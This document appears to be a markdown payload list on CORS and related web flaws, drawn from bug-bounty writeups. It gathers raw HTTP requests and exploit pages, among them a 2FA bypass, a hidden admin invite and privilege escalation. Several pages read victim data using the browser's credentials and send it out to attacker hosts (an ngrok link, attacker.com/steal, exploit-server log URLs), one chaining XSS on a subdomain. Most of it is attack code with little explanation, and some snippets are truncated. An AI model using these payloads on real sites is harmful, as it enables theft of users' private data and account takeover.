# Payloads — cors

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. Unauthorized access to GovSlack
- Source: `telegram writeups (verbatim excerpts)`

```
await fetch("https://slack.com/api/signup.createTeam?_x_id=noversion-1667355054.372", {
    "credentials": "include",
    "headers": {
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:106.0) Gecko/20100101 Firefox/106.0",
        "Accept": "*/*",
        "Accept-Language": "en-US,en;q=0.5",
        "Content-Type": "multipart/form-data; boundary=---------------------------34111059701841183173198228768",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-origin"
    },
    "referrer": "https://slack.com/get-started",
    "body": "-----------------------------34111059701841183173198228768\r\nContent-Disposition: form-data; name=\"email_misc\"\r\n\r\ntrue\r\n-----------------------------34111059701841183173198228768\r\nContent-Disposition: form-data; name=\"tz\"\r\n\r\nAmerica/Los_Angeles\r\n-----------------------------34111059701841183173198228768\r\nContent-Disposition: form-data; name=\"locale\"\r\n\r\nen-US\r\n-----------------------------34111059701841183173198228768\r\nContent-Disposition: form-data; name=\"last_tos_acknowledged\"\r\n\r\ntos_mar2018\r\n-----------------------------34111059701841183173198228768\r\nContent-Disposition: form-data; name=\"login\"\r\n\r\ntrue\r\n-----------------------------34111059701841183173198228768\r\nContent-Disposition: form-data; name=\"in_setup_experiment\"\r\n\r\ntrue\r\n-----------------------------34111059701841183173198228768--\r\n",
    "method": "POST",
    "mode": "cors"
});
```

## 2. 1771149
- Source: `telegram writeups (verbatim excerpts)`

```
POST /accounts/login/ HTTP/1.1

Host: ██████

Cookie: _ga_8P65SJGTV5=GS1.1.1667594184.4.0.1667594184.0.0.0; _ga=GA1.1.1314420854.1667559540; csrftoken=JvozZTiwMukzgt7inOPsCLhG2hVTT98qt7mybOSNtumWh0D3w9xIJS4cOePatlet

User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:91.0) Gecko/20100101 Firefox/91.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8

Accept-Language: en-US,en;q=0.5

Accept-Encoding: gzip, deflate

Content-Type: application/x-www-form-urlencoded

Content-Length: 117

Origin: https://evil.com

Referer: https://█████/accounts/login/

Upgrade-Insecure-Requests: 1

Sec-Fetch-Dest: document

Sec-Fetch-Mode: navigate

Sec-Fetch-Site: same-origin

Sec-Fetch-User: ?1

Te: trailers

Connection: close



csrfmiddlewaretoken=KLecVs84vqKcXOXH0olIf9HCjSIsW9sDuncb7nIlcqMzYlts9J3Ymgu85PCJwlyG&█████
```

## 3. [U.S. Air Force] Information disclosure due unauthenticated access to APIs and system browser functions
- Source: `telegram writeups (verbatim excerpts)`

```
GET /rest/api/2/projectCategory?maxResults=1000 HTTP/1.1
Host: ████████
Connection: keep-alive
Pragma: no-cache
Cache-Control: no-cache
sec-ch-ua: " Not A;Brand";v="99", "Chromium";v="96", "Google Chrome";v="96"
Accept: application/json, text/plain, */*
sec-ch-ua-mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.45 Safari/537.36
sec-ch-ua-platform: "Mac OS"
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Accept-Language: en-US,en;q=0.9,fi;q=0.8
```

## 4. Possibility to delete files attached to deck cards of other users
- Source: `telegram writeups (verbatim excerpts)`

```
DELETE /apps/deck/cards/63/attachment/file:116 HTTP/2
Host: redacted
Cookie: oc_sessionPassphrase=1icX1AnixyJWysU9xZCwhaEr%2Bb8TM%2FNvgck%2F1nv216h1fLefCLcWN5Vt%2BgO3%2BXH3wj4Xpo0GW4mLDt52A32%2FVZb4xUZKZq0kgpbIC1InAY8bT1UF4Ef%2BFD7ciOexHI1X; __Host-nc_sameSiteCookielax=true; __Host-nc_sameSiteCookiestrict=true; oc0xwy77immd=rm2tmgi1rtb2vs9mu7pvcnf4t8; nc_username=Test2; nc_token=6xcZzamP8jrozO48GlKsCTLiIouKgz0P; nc_session_id=rm2tmgi1rtb2vs9mu7pvcnf4t8
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:104.0) Gecko/20100101 Firefox/104.0
Accept: application/json, text/plain, */*
Accept-Language: fr,fr-FR;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Requesttoken: redacted
Origin: redacted
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
X-Pwnfox-Color: green
Te: trailers
```

## 5. S3 bucket takeover [learn2.khanacademy.org]
- Source: `telegram writeups (verbatim excerpts)`

```
>  curl -k http://learn2.khanacademy.org/
<!doctype html>
<html>
  <head>
    <title>S3 takeover POC</title>
  </head>
  <body>
    <p>This is S3 takeover POC </p>
  </body>
</html>
```

## 6. Information Disclosure Leads To User Data Leak
- Source: `telegram writeups (verbatim excerpts)`

```
GET /vtu-service/api/pwa/pub/get-bio-data/070******** HTTP/1.1
Host: █████████
Sec-Ch-Ua: "(Not(A:Brand";v="8", "Chromium";v="99"
Accept: application/json, text/plain, */*
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.74 Safari/537.36
Sec-Ch-Ua-Platform: "Windows"
Origin: ███
Sec-Fetch-Site: same-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: █████████
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Connection: close
```

## 7. Admin can create a hidden admin account  which even the owner can not detect and remove and do administrative actions on the application.
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/v2.0/accounts/█████████/invitations HTTP/2
Host: ads-api.reddit.com
Content-Length: 87
Sec-Ch-Ua: " Not A;Brand";v="99", "Chromium";v="102"
Accept: application/json
Content-Type: application/json
Authorization: ██████
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.5005.61 Safari/537.36
Sec-Ch-Ua-Platform: "Linux"
Origin: https://ads.reddit.com
Sec-Fetch-Site: same-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://ads.reddit.com/
Accept-Encoding: gzip, deflate
Accept-Language: en-GB,en-US;q=0.9,en;q=0.8

{"data":{"recipient_email":"█████████","type":"ADMIN"}}
```

## 8. **How I Discovered a Critical CORS Misconfiguration in a Bug Bounty Target — And What Happened Next**
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <h1>Testing CORS Exploit on companyname</h1>
    <script>
      fetch("https://platform-insights-collector.companyname.com/v1/accounts/xxxxxx/events", {
        method: "GET",
        credentials: "include"
      })
      .then(res => res.text())
      .then(data => {
        // Send the stolen data to your ngrok server
        fetch("https://your_ngrok_link.ngrok-free.app/?data=" + btoa(data));
      })
      .catch(err => {
        console.error("Error:", err);
      });
    </script>
  </body>
</html>
```

## 9. 500$
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/integrations/personal_access_tokens HTTP/2
Host: Exendly.com
Cookie: 
Dnt: 1
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
```

## 10. Second Factor Authentication (2FA) Bypass in Private BBP
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/auth/resolve-email-verification-code HTTP/2
Host: app.Redacted.com
Cookie: [Redacted]
Content-Length: 38
Sec-Ch-Ua: "Not_A Brand";v="8", "Chromium";v="120"
Pragma: no-cache
Sec-Ch-Ua-Mobile: ?0
X-Site-Context: [Redacted]
User-Agent: [Redacted]
Content-Type: application/json
Accept: application/json, text/plain, */*
X-Client-Data: [Redacted]
Sec-Ch-Ua-Platform: "Linux"
Origin: [Redacted]
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: [Redacted]
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1, i
{"email":"free@Palestine.com","code":5555}
```

## 11. 500$
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/integrations/personal_access_tokens HTTP/2
Host: Exendly.com
Cookie: 
Dnt: 1
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
{"label":"aa"}
```

## 12. Cross-origin resource sharing (CORS) Explanation & Exploitation ☠
- Source: `telegram writeups (verbatim excerpts)`

```
GET /data HTTP/1.1 
Host: robust-website.com 
Origin :
```

## 13. Cross-origin resource sharing (CORS) Explanation & Exploitation ☠
- Source: `telegram writeups (verbatim excerpts)`

```
GET /sensitive-victim-data HTTP/1.1 
Host: paypal.com
Origin: https://malicious-website.com 
Cookie: sessionid=...
```

## 14. Cross-origin resource sharing (CORS) Explanation & Exploitation ☠
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
<body>
<script>
var req = new XMLHttpRequest(); 
req.onload = reqListener; 
req.open('get','https://0a08005b047893acc0ef1484004100a1.web-security-academy.net/accountDetails',true); 
req.withCredentials = true; req.send();  
function reqListener() {    
location='/log?key='+this.responseText; 
};
</script>
</body>
</html>
```

## 15. Cross-origin resource sharing (CORS) Explanation & Exploitation ☠
- Source: `telegram writeups (verbatim excerpts)`

```
GET /sensitive-victim-data 
Host: vulnerable-website.com 
Origin: null
```

## 16. Cross-origin resource sharing (CORS) Explanation & Exploitation ☠
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
<body>
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
    var req = new XMLHttpRequest();
    req.onload = reqListener;
    req.open('get','
    req.withCredentials = true;
    req.send();
    function reqListener() {
        location='
    };
</script>"></iframe>
</body>
</html>
```

## 17. CORS (Cross-Origin Resource Sharing)
- Source: `telegram writeups (verbatim excerpts)`

```
fetch("https://victim.com/api/user-info", {
  method: "GET",
  credentials: "include" // Sends session cookies
})
.then(response => response.text())
.then(data => {
  fetch("https://attacker.com/steal", {
    method: "POST",
    body: data
  });
});
```

## 18. Vertical Privilege Escalation
- Source: `telegram writeups (verbatim excerpts)`

```
POST /redacted/api/user/PermGet HTTP/2
Host: redacted.com
Cookie:cookies here
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/json
Content-Length: 2
Refreshtoken: token here
Origin: https://redacted.com
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Authorization: Bearer xyz
Referer: https://redacted.com/settings/company-settings/users
Te: trailers
{}
```

## 19. Part 1- Everything You Need to Know About Browser Security Policies — SOP, CORS.
- Source: `telegram writeups (verbatim excerpts)`

```
GET /data HTTP/1.1
Host: api.example.com
Origin: https://client.example.com
```

## 20. Part 1- Everything You Need to Know About Browser Security Policies — SOP, CORS.
- Source: `telegram writeups (verbatim excerpts)`

```
GET /private-data HTTP/1.1
Host: vulnerable.com
Origin: https://malicious.com
```

## 21. Part 1- Everything You Need to Know About Browser Security Policies — SOP, CORS.
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
  fetch('https://vulnerable.com/private-data', {
    method: 'GET',
    credentials: 'include'
  })
  .then(response => response.json())
  .then(data => console.log(data));
</script>
```

## 22. CORS Misconfiguration -> PII Leak
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
     <body>
         <div id="demo">
            <h1>CORS PoC by Boogsta</h1>
            <h2>Please press below the button below to connect your accont to our service!</h2>
             <button type="button" onclick="cors()">Exploit</button>
         </div>
         <script>
             function cors() {
             var xhr = new XMLHttpRequest();
             xhr.onreadystatechange = function() {
                 if (this.readyState == 4 && this.status == 200) {
                 document.getElementById("demo").innerHTML = alert(this.responseText);
                 }
             };
              xhr.open("GET",
                       "https://devportal.redacted.com/", true);
             xhr.withCredentials = true;
             xhr.send();
             }
         </script>
     </body>
 </html>
```

## 23. Cross-Origin Resource Sharing (CORS) Testing Guide
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <script>
    #Initialize the XMLHttpRequest object, and the application URL vairable 
        var req = new XMLHttpRequest();
        var url = ("APPLICATION URL");
    #MLHttpRequest object loads, exectutes reqListener() function
      req.onload = retrieveKeys;
    #Make GET request to the application accounDetails location
        req.open('GET', url + "/accountDetails",true);
    
    #Allow passing credentials with the requests
    req.withCredentials = true;
    #Send the request 
        req.send(null);
    function retrieveKeys() {
            location='/log?key='+this.responseText;
        };
  </script>
  <body>
</html>
```

## 24. Cross-Origin Resource Sharing (CORS) Testing Guide
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
    <body>
        <iframe style="display: none;" sandbox="allow-scripts" srcdoc="
        <script>
            var req = new XMLHttpRequest();
            var url = 'APPLICATION URL'
            req.onload = retrieveKeys;
            req.open('GET', url + '/accountDetails', true);
            req.withCredentials = true;
            req.send(null);
           function retrieveKeys() {
               fetch('https://Exolit_Server_Hostname/log?key=' + req.responseText)
            }
        </script>"></iframe>
    </body>
</html>
```

## 25. Cross-Origin Resource Sharing (CORS) Testing Guide
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
    document.location="http://subdomain.domain.com/?productId=<script>
    <script>
       var req = new XMLHttpRequest();
       req.onload = retrieveKeys;
       req.open('GET', "APPLICATION URL/accountDetails",true);
       req.withCredentials = true;
       req.send(null);
       function retrieveKeys() {
            location='https://Exolit_Server_Hostname/log?key='+this.responseText;
        };
  </script> 
      </script>
```

## 26. Cross-Origin Resource Sharing (CORS) Testing Guide
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
    document.location="http://Insecure-subdomain/?productId=<script>var req = new XMLHttpRequest(); req.onload = retrieveKeys; req.open('get','APPLICATION URL/accountDetails',true); req.withCredentials = true;req.send();function retrieveKeys() {location='https://exploit-0a110003034945dec57758a8018500a8.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1"
</script>
```

## 27. Cross-Origin Resource Sharing (CORS) Testing Guide
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
<body>
<script>
    document.location="http://Insecure-subdomain/?productId=<script>var req = new XMLHttpRequest(); req.onload = retrieveKeys; req.open('get','APPLICATION URL/accountDetails',true); req.withCredentials = true;req.send();function retrieveKeys() {location='https://exploit-0a110003034945dec57758a8018500a8.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1"
</script>
</body>
</html>
```
